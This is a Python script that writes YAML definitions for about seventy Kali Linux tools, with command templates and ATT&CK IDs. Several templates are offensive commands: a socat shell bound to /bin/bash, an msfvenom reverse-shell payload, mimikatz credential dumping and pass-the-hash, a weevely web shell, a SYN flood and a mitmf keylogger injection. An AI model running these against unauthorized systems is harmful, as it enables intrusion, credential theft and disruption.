"""Generate YAML tool definitions for all major Kali Linux tools.

Run: uv run python scripts/generate_tools.py
Skips tools that already have a definition file.
"""
import os
from pathlib import Path

TOOLS_DIR = Path(__file__).parent.parent / "tools"
TOOLS_DIR.mkdir(exist_ok=True)

TOOLS = [
    # ── Information Gathering ──────────────────────────────────────────────
    ("theharvester", "Passive email, subdomain, IP, and name enumeration from public sources", "theHarvester",
     [("Harvest emails and subdomains", "theHarvester -d {domain} -b all", "theHarvester -d example.com -b all"),
      ("Google source only", "theHarvester -d {domain} -b google -l 200", None)],
     ["T1596", "T1589"]),

    ("recon-ng", "Full-featured web reconnaissance framework with modular design", "recon-ng",
     [("Launch interactive console", "recon-ng", None),
      ("Run module directly", "recon-ng -m {module} -o SOURCE={target}", None)],
     ["T1596", "T1589.002"]),

    ("sublist3r", "Fast subdomain enumeration using multiple search engines", "sublist3r",
     [("Basic subdomain enum", "sublist3r -d {domain}", "sublist3r -d example.com"),
      ("With bruteforce", "sublist3r -d {domain} -b -t {threads}", None)],
     ["T1596.001"]),

    ("shodan", "Query Shodan internet-wide scan database from CLI", "shodan",
     [("Search for service", "shodan search '{query}'", "shodan search 'apache port:80'"),
      ("Host info", "shodan host {ip}", None),
      ("Download results", "shodan download {outfile} '{query}'", None)],
     ["T1596.005"]),

    ("whois", "Domain/IP registration and ownership lookup", "whois",
     [("Domain lookup", "whois {domain}", "whois example.com"),
      ("IP lookup", "whois {ip}", None)],
     ["T1596"]),

    ("dmitry", "Deep magic information gathering tool — ports, subdomains, emails", "dmitry",
     [("Full scan", "dmitry -winsepo {outfile} {target}", "dmitry -winsepo out.txt example.com"),
      ("Port scan + subdomains", "dmitry -ps {target}", None)],
     ["T1596", "T1046"]),

    ("netdiscover", "ARP-based network host discovery", "netdiscover",
     [("Active scan of subnet", "netdiscover -r {cidr}", "netdiscover -r 192.168.1.0/24"),
      ("Passive mode", "netdiscover -p -i {interface}", None)],
     ["T1018", "T1040"]),

    ("nuclei", "Fast template-based vulnerability scanner", "nuclei",
     [("Scan with all templates", "nuclei -u {target} -o {outfile}", "nuclei -u https://example.com -o results.txt"),
      ("Specific severity", "nuclei -u {target} -severity {severity}", None),
      ("Scan from list", "nuclei -l {targets_file} -t {template_dir}", None)],
     ["T1595", "T1190"]),

    ("amass", "In-depth attack surface mapping and asset discovery", "amass",
     [("Passive enum", "amass enum -passive -d {domain}", "amass enum -passive -d example.com"),
      ("Active enum", "amass enum -active -d {domain} -o {outfile}", None)],
     ["T1596.001"]),

    # ── Vulnerability Analysis ─────────────────────────────────────────────
    ("lynis", "Security auditing and hardening tool for Unix/Linux", "lynis",
     [("Full system audit", "lynis audit system", None),
      ("Quick scan", "lynis audit system --quick", None),
      ("Remote audit", "lynis audit system --ssh-user {user} --remote {host}", None)],
     ["T1082", "T1518"]),

    ("openvas", "Open Vulnerability Assessment Scanner (GVM) management CLI", "gvm-cli",
     [("Start GVM services", "gvm-start", None),
      ("List targets", "gvm-cli socket --xml '<get_targets/>'", None)],
     ["T1595", "T1190"]),

    ("legion", "Automated network scanner and vulnerability identifier", "legion",
     [("Launch GUI", "legion", None)],
     ["T1595", "T1046"]),

    # ── Web Application Analysis ───────────────────────────────────────────
    ("burpsuite", "Integrated web application security testing platform", "burpsuite",
     [("Launch Community Edition", "burpsuite &", None)],
     ["T1190", "T1059.007"]),

    ("zaproxy", "OWASP Zed Attack Proxy for web app testing", "zaproxy",
     [("Launch GUI", "zaproxy &", None),
      ("Daemon mode with API", "zaproxy -daemon -port {port} -config api.key={apikey}", None),
      ("Spider and active scan", "zaproxy -cmd -quickurl {target} -quickout {outfile}", None)],
     ["T1190", "T1595.002"]),

    ("wpscan", "WordPress vulnerability scanner", "wpscan",
     [("Full scan", "wpscan --url {target} --enumerate ap,at,cb,dbe", "wpscan --url http://example.com --enumerate ap,at,cb,dbe"),
      ("User enum", "wpscan --url {target} --enumerate u", None),
      ("Password attack", "wpscan --url {target} -U {userlist} -P {passlist}", None)],
     ["T1190", "T1078"]),

    ("dirb", "Web content scanner using wordlists", "dirb",
     [("Basic scan", "dirb {target} {wordlist}", "dirb http://example.com /usr/share/dirb/wordlists/common.txt"),
      ("Recursive scan", "dirb {target} -r", None)],
     ["T1083", "T1595.002"]),

    ("wfuzz", "Web application fuzzer", "wfuzz",
     [("Directory fuzz", "wfuzz -c -w {wordlist} --hc 404 {target}/FUZZ", "wfuzz -c -w /usr/share/wordlists/dirb/common.txt --hc 404 http://target/FUZZ"),
      ("Parameter fuzz", "wfuzz -c -w {wordlist} --hc 404 '{target}?FUZZ=value'", None),
      ("POST body fuzz", "wfuzz -c -w {wordlist} -d 'user=FUZZ&pass=test' {target}", None)],
     ["T1190", "T1595.002"]),

    ("xsstrike", "Advanced XSS detection and exploitation suite", "xsstrike",
     [("Scan URL for XSS", "xsstrike -u '{target}'", "xsstrike -u 'http://example.com/search?q=test'"),
      ("Crawl and scan", "xsstrike -u {target} --crawl", None)],
     ["T1059.007"]),

    ("commix", "Automated command injection and exploitation tool", "commix",
     [("Basic scan", "commix --url='{target}'", "commix --url='http://example.com/page?id=1'"),
      ("POST data", "commix --url={target} --data='{postdata}'", None)],
     ["T1059", "T1190"]),

    # ── Database Assessment ────────────────────────────────────────────────
    ("sqlninja", "SQL Server injection and takeover tool", "sqlninja",
     [("Mode: test", "sqlninja -m t -f {configfile}", None),
      ("Mode: fingerprint", "sqlninja -m f -f {configfile}", None)],
     ["T1190", "T1059.003"]),

    ("nosqlmap", "MongoDB and NoSQL injection assessment tool", "nosqlmap",
     [("Launch interactive", "nosqlmap", None),
      ("Scan target", "nosqlmap --attack {target}", None)],
     ["T1190"]),

    # ── Password Attacks ───────────────────────────────────────────────────
    ("john", "John the Ripper — offline password hash cracker", "john",
     [("Auto crack hash file", "john {hashfile}", "john hashes.txt"),
      ("Wordlist attack", "john --wordlist={wordlist} {hashfile}", None),
      ("Show cracked", "john --show {hashfile}", None),
      ("Specify format", "john --format={format} --wordlist={wordlist} {hashfile}", None)],
     ["T1110.002"]),

    ("hashcat", "GPU-accelerated password hash cracker", "hashcat",
     [("Dictionary attack", "hashcat -m {hashtype} -a 0 {hashfile} {wordlist}", "hashcat -m 0 -a 0 hashes.txt rockyou.txt"),
      ("Brute force mask", "hashcat -m {hashtype} -a 3 {hashfile} {mask}", None),
      ("Rule-based", "hashcat -m {hashtype} -a 0 {hashfile} {wordlist} -r {rulefile}", None)],
     ["T1110.002"]),

    ("medusa", "Speedy parallel network login brute-forcer", "medusa",
     [("SSH brute force", "medusa -h {target} -u {user} -P {passlist} -M ssh", "medusa -h 192.168.1.1 -u root -P rockyou.txt -M ssh"),
      ("HTTP form", "medusa -h {target} -u {user} -P {passlist} -M http", None)],
     ["T1110.003"]),

    ("crackmapexec", "Network protocol toolkit for Windows/AD assessment", "crackmapexec",
     [("SMB enum", "crackmapexec smb {target} -u {user} -p {password}", "crackmapexec smb 192.168.1.0/24 -u admin -p password"),
      ("Spray passwords", "crackmapexec smb {target} -u {userlist} -p {passlist} --continue-on-success", None),
      ("Dump SAM", "crackmapexec smb {target} -u {user} -p {password} --sam", None),
      ("LDAP enum", "crackmapexec ldap {target} -u {user} -p {password} --users", None)],
     ["T1110.003", "T1003.002", "T1087.002"]),

    ("mimikatz", "Windows credential extraction tool", "mimikatz",
     [("Dump credentials", 'mimikatz "privilege::debug" "sekurlsa::logonpasswords" exit', None),
      ("Pass the hash", 'mimikatz "sekurlsa::pth /user:{user} /ntlm:{hash} /domain:{domain}" exit', None),
      ("Dump SAM", 'mimikatz "lsadump::sam" exit', None)],
     ["T1003.001", "T1550.002"]),

    ("cewl", "Custom wordlist generator from website content", "cewl",
     [("Generate wordlist", "cewl {target} -w {outfile}", "cewl http://example.com -w wordlist.txt"),
      ("With min word length", "cewl {target} -m {minlength} -w {outfile}", None),
      ("With depth", "cewl {target} -d {depth} -w {outfile}", None)],
     ["T1589"]),

    ("crunch", "Wordlist generator for custom character sets", "crunch",
     [("Basic generation", "crunch {min} {max} {charset} -o {outfile}", "crunch 8 10 abcdefghijklmnopqrstuvwxyz0123456789 -o wordlist.txt"),
      ("Pattern based", "crunch {min} {max} -t {pattern} -o {outfile}", None)],
     ["T1110.003"]),

    ("hash-identifier", "Identify hash types from sample hashes", "hash-identifier",
     [("Identify hash", "hash-identifier", None)],
     ["T1110.002"]),

    # ── Wireless Attacks ───────────────────────────────────────────────────
    ("airmon-ng", "Enable/disable monitor mode on wireless interfaces", "airmon-ng",
     [("Enable monitor mode", "airmon-ng start {interface}", "airmon-ng start wlan0"),
      ("Stop monitor mode", "airmon-ng stop {interface}", None),
      ("Kill interfering procs", "airmon-ng check kill", None)],
     ["T1040"]),

    ("airodump-ng", "802.11 packet capture and AP/client discovery", "airodump-ng",
     [("Capture all networks", "airodump-ng {interface}", "airodump-ng wlan0mon"),
      ("Target specific AP", "airodump-ng -c {channel} --bssid {bssid} -w {outfile} {interface}", None)],
     ["T1040", "T1133"]),

    ("aireplay-ng", "Packet injection for de-auth and replay attacks", "aireplay-ng",
     [("Deauth clients", "aireplay-ng -0 {count} -a {bssid} {interface}", "aireplay-ng -0 10 -a AA:BB:CC:DD:EE:FF wlan0mon"),
      ("Fake auth", "aireplay-ng -1 0 -a {bssid} {interface}", None)],
     ["T1498"]),

    ("aircrack-ng", "WEP/WPA/WPA2 key cracker", "aircrack-ng",
     [("Crack WPA handshake", "aircrack-ng -w {wordlist} {capfile}", "aircrack-ng -w rockyou.txt capture.cap"),
      ("Crack WEP", "aircrack-ng {capfile}", None)],
     ["T1110.002"]),

    ("kismet", "Wireless network detector, sniffer, and IDS", "kismet",
     [("Start Kismet", "kismet -c {interface}", "kismet -c wlan0"),
      ("Headless capture", "kismet --no-ncurses -c {interface}", None)],
     ["T1040"]),

    ("wifite", "Automated wireless auditing tool", "wifite",
     [("Attack all nearby WPA", "wifite --wpa", None),
      ("Target specific BSSID", "wifite --bssid {bssid}", None),
      ("Automated WPS attack", "wifite --wps", None)],
     ["T1110", "T1040"]),

    ("reaver", "WPS brute-force attack tool", "reaver",
     [("WPS PIN attack", "reaver -i {interface} -b {bssid} -vv", "reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv"),
      ("With delay", "reaver -i {interface} -b {bssid} -d {delay}", None)],
     ["T1110.003"]),

    ("bully", "WPS brute force alternative to reaver", "bully",
     [("Basic WPS attack", "bully {interface} -b {bssid} -e {essid} -c {channel}", None)],
     ["T1110.003"]),

    ("pixiewps", "Offline WPS PIN brute-force (pixie dust attack)", "pixiewps",
     [("Pixie dust attack", "pixiewps -e {pke} -r {pkr} -s {e-hash1} -z {e-hash2} -a {authkey} -n {e-nonce}", None)],
     ["T1110"]),

    # ── Reverse Engineering ────────────────────────────────────────────────
    ("ghidra", "NSA reverse engineering framework", "ghidra",
     [("Launch GUI", "ghidra &", None),
      ("Headless analysis", "ghidra-headless {projectdir} {projectname} -import {binary} -analyse", None)],
     ["T1027"]),

    ("radare2", "Advanced open-source reverse engineering framework", "radare2",
     [("Analyze binary", "r2 -A {binary}", "r2 -A ./target_binary"),
      ("Debug binary", "r2 -d {binary}", None),
      ("Disassemble function", "r2 -A -q -c 'pdf @ main' {binary}", None)],
     ["T1027"]),

    ("gdb", "GNU Debugger for binary analysis and exploitation", "gdb",
     [("Debug binary", "gdb {binary}", "gdb ./target"),
      ("Attach to process", "gdb -p {pid}", None),
      ("Run with args", "gdb --args {binary} {args}", None)],
     ["T1027"]),

    ("apktool", "Android APK decompilation and repackaging", "apktool",
     [("Decompile APK", "apktool d {apkfile} -o {outdir}", "apktool d app.apk -o app_decoded"),
      ("Repackage APK", "apktool b {dir} -o {outapk}", None)],
     ["T1027.001"]),

    ("jadx", "DEX to Java decompiler for Android analysis", "jadx",
     [("Decompile to Java", "jadx {dexfile} -d {outdir}", "jadx classes.dex -d output/"),
      ("GUI mode", "jadx-gui {apkfile}", None)],
     ["T1027.001"]),

    # ── Exploitation Tools ─────────────────────────────────────────────────
    ("msfconsole", "Metasploit Framework interactive console", "msfconsole",
     [("Launch console", "msfconsole", None),
      ("Execute resource script", "msfconsole -r {scriptfile}", None),
      ("Run module directly", "msfconsole -q -x 'use {module}; set RHOSTS {target}; run; exit'", None)],
     ["T1203", "T1059", "T1190"]),

    ("msfvenom", "Metasploit payload generator and encoder", "msfvenom",
     [("Generate reverse shell", "msfvenom -p {payload} LHOST={lhost} LPORT={lport} -f {format} -o {outfile}", "msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f elf -o shell"),
      ("List payloads", "msfvenom -l payloads", None)],
     ["T1587.001"]),

    ("searchsploit", "Offline Exploit-DB search tool", "searchsploit",
     [("Search exploits", "searchsploit {term}", "searchsploit apache 2.4"),
      ("Show exploit path", "searchsploit -p {eid}", None),
      ("Copy to current dir", "searchsploit -m {eid}", None)],
     ["T1203", "T1588.005"]),

    ("beef-xss", "Browser Exploitation Framework for XSS attacks", "beef-xss",
     [("Start BeEF", "beef-xss", None)],
     ["T1059.007", "T1185"]),

    ("setoolkit", "Social Engineering Toolkit", "setoolkit",
     [("Launch SET", "setoolkit", None)],
     ["T1566", "T1598"]),

    ("armitage", "Metasploit GUI for team-based red teaming", "armitage",
     [("Launch Armitage", "armitage &", None)],
     ["T1203", "T1059"]),

    # ── Sniffing & Spoofing ────────────────────────────────────────────────
    ("wireshark", "Graphical network protocol analyzer", "wireshark",
     [("Capture on interface", "wireshark -i {interface} &", "wireshark -i eth0 &"),
      ("Open capture file", "wireshark {capfile}", None),
      ("CLI capture (tshark)", "tshark -i {interface} -w {outfile}", None)],
     ["T1040"]),

    ("tcpdump", "Command-line packet capture and analysis", "tcpdump",
     [("Capture on interface", "tcpdump -i {interface} -w {outfile}", "tcpdump -i eth0 -w capture.pcap"),
      ("Filter by host", "tcpdump -i {interface} host {target} -w {outfile}", None),
      ("Read capture file", "tcpdump -r {capfile}", None)],
     ["T1040"]),

    ("ettercap", "Comprehensive network MITM attack suite", "ettercap",
     [("ARP poison MITM", "ettercap -T -M arp:remote /{target1}// /{target2}//", None),
      ("Launch GUI", "ettercap -G &", None)],
     ["T1557.002"]),

    ("bettercap", "Modern MITM and network attack framework", "bettercap",
     [("Launch interactive", "bettercap -iface {interface}", "bettercap -iface eth0"),
      ("ARP spoof", "bettercap -iface {interface} -eval 'arp.spoof on'", None),
      ("HTTP proxy", "bettercap -iface {interface} -eval 'http.proxy on'", None)],
     ["T1557", "T1040"]),

    ("dsniff", "Network password sniffer suite", "dsniff",
     [("Sniff passwords", "dsniff -i {interface}", "dsniff -i eth0"),
      ("URL sniffer", "urlsnarf -i {interface}", None),
      ("File sniffer", "filesnarf -i {interface}", None)],
     ["T1040", "T1557"]),

    ("macchanger", "MAC address spoofing utility", "macchanger",
     [("Set random MAC", "macchanger -r {interface}", "macchanger -r eth0"),
      ("Set specific MAC", "macchanger -m {mac} {interface}", None),
      ("Show current MAC", "macchanger -s {interface}", None)],
     ["T1036"]),

    ("responder", "LLMNR/NBT-NS/MDNS poisoner and credential catcher", "responder",
     [("Start on interface", "responder -I {interface} -wrf", "responder -I eth0 -wrf"),
      ("Analyze mode only", "responder -I {interface} -A", None)],
     ["T1557.001", "T1040"]),

    # ── Post Exploitation ──────────────────────────────────────────────────
    ("empire", "PowerShell/Python post-exploitation framework", "empire",
     [("Start Empire server", "empire --rest --username {user} --password {password}", None),
      ("Launch client", "empire --client", None)],
     ["T1059.001", "T1059.006"]),

    ("weevely", "PHP web shell for post-exploitation", "weevely",
     [("Generate shell", "weevely generate {password} {outfile}", "weevely generate s3cr3t shell.php"),
      ("Connect to shell", "weevely {url} {password}", "weevely http://example.com/shell.php s3cr3t")],
     ["T1505.003", "T1059.006"]),

    ("veil", "AV-evasion payload generator framework", "veil",
     [("Launch Veil", "veil", None),
      ("Generate payload", "veil -t Evasion -p {payload} --ip {lhost} --port {lport} -o {outname}", None)],
     ["T1027", "T1587.001"]),

    # ── Forensics ─────────────────────────────────────────────────────────
    ("autopsy", "Digital forensics platform and GUI", "autopsy",
     [("Launch GUI", "autopsy &", None)],
     ["T1005"]),

    ("volatility", "Memory forensics framework", "volatility",
     [("Image info", "volatility -f {imagefile} imageinfo", "volatility -f memory.dmp imageinfo"),
      ("List processes", "volatility -f {imagefile} --profile={profile} pslist", None),
      ("Network connections", "volatility -f {imagefile} --profile={profile} netscan", None),
      ("Dump process", "volatility -f {imagefile} --profile={profile} procdump -p {pid} -D {outdir}", None)],
     ["T1005", "T1057"]),

    ("binwalk", "Firmware analysis and extraction tool", "binwalk",
     [("Analyze firmware", "binwalk {firmware}", "binwalk firmware.bin"),
      ("Extract contents", "binwalk -e {firmware}", None),
      ("Signature scan", "binwalk -B {firmware}", None)],
     ["T1027"]),

    ("foremost", "File carving and data recovery tool", "foremost",
     [("Carve files from image", "foremost -i {image} -o {outdir}", "foremost -i disk.img -o recovered/"),
      ("Specific file types", "foremost -t {types} -i {image} -o {outdir}", None)],
     ["T1005"]),

    ("ddrescue", "Data recovery tool for failing drives", "ddrescue",
     [("Clone drive", "ddrescue {source} {dest} {logfile}", "ddrescue /dev/sda image.img rescue.log"),
      ("Retry bad sectors", "ddrescue -d -r3 {source} {dest} {logfile}", None)],
     ["T1005"]),

    ("bulk-extractor", "High-speed digital forensics scanner", "bulk_extractor",
     [("Full scan", "bulk_extractor -o {outdir} {image}", "bulk_extractor -o output/ disk.img"),
      ("Scan for emails", "bulk_extractor -E email -o {outdir} {image}", None)],
     ["T1005", "T1552"]),

    ("exiftool", "Read and write metadata from files", "exiftool",
     [("Show all metadata", "exiftool {file}", "exiftool photo.jpg"),
      ("Remove all metadata", "exiftool -all= {file}", None),
      ("Recursive scan", "exiftool -r {directory}", None)],
     ["T1592", "T1589"]),

    # ── Reporting Tools ────────────────────────────────────────────────────
    ("dradis", "Collaboration and reporting framework for pentesters", "dradis",
     [("Start Dradis server", "dradis start", None)],
     []),

    ("faraday", "Integrated multiuser pentest environment", "faraday-client",
     [("Launch Faraday", "faraday-client &", None),
      ("Start server", "faraday-server &", None)],
     []),

    # ── Social Engineering ─────────────────────────────────────────────────
    ("gophish", "Open-source phishing framework", "gophish",
     [("Start Gophish", "./gophish &", None)],
     ["T1566.001", "T1566.002"]),

    # ── Sniffing/Network Utilities ─────────────────────────────────────────
    ("socat", "Bidirectional data relay — netcat on steroids", "socat",
     [("Reverse shell listener", "socat TCP-LISTEN:{port},reuseaddr,fork EXEC:/bin/bash", "socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash"),
      ("Connect to listener", "socat TCP:{target}:{port} EXEC:/bin/bash", None),
      ("Port forward", "socat TCP-LISTEN:{lport},fork TCP:{target}:{rport}", None)],
     ["T1090", "T1059"]),

    ("hping3", "TCP/IP packet assembler and network testing tool", "hping3",
     [("SYN scan", "hping3 -S -p {port} {target}", "hping3 -S -p 80 192.168.1.1"),
      ("Flood test", "hping3 --flood -S -p {port} {target}", None),
      ("Traceroute", "hping3 --traceroute -V -1 {target}", None)],
     ["T1046", "T1498"]),

    ("mitmf", "Man-in-the-Middle Framework with plugin support", "mitmf",
     [("ARP spoof with spoof plugin", "mitmf --arp --spoof --gateway {gateway} --target {target} -i {interface}", None),
      ("Inject JS", "mitmf --arp --spoof --gateway {gateway} --target {target} -i {interface} --jskeylogger", None)],
     ["T1557", "T1040"]),
]


def make_yaml(name: str, purpose: str, binary: str,
              invocations: list, attack_ids: list) -> str:
    lines = [
        f"name: {name}",
        f"purpose: {purpose}",
        f"binary: {binary}",
        "invocations:",
    ]
    for inv in invocations:
        desc, tmpl, example = inv
        lines.append(f"  - description: {desc}")
        lines.append(f"    template: \"{tmpl}\"")
        if example:
            lines.append(f"    example: \"{example}\"")
    if attack_ids:
        lines.append("attack_technique_ids:")
        for tid in attack_ids:
            lines.append(f"  - {tid}")
    return "\n".join(lines) + "\n"


created = 0
skipped = 0
for tool in TOOLS:
    name = tool[0]
    dest = TOOLS_DIR / f"{name}.yaml"
    if dest.exists():
        skipped += 1
        continue
    dest.write_text(make_yaml(*tool), encoding="utf-8")
    created += 1
    print(f"  created  {name}.yaml")

print(f"\nDone: {created} created, {skipped} already existed.")
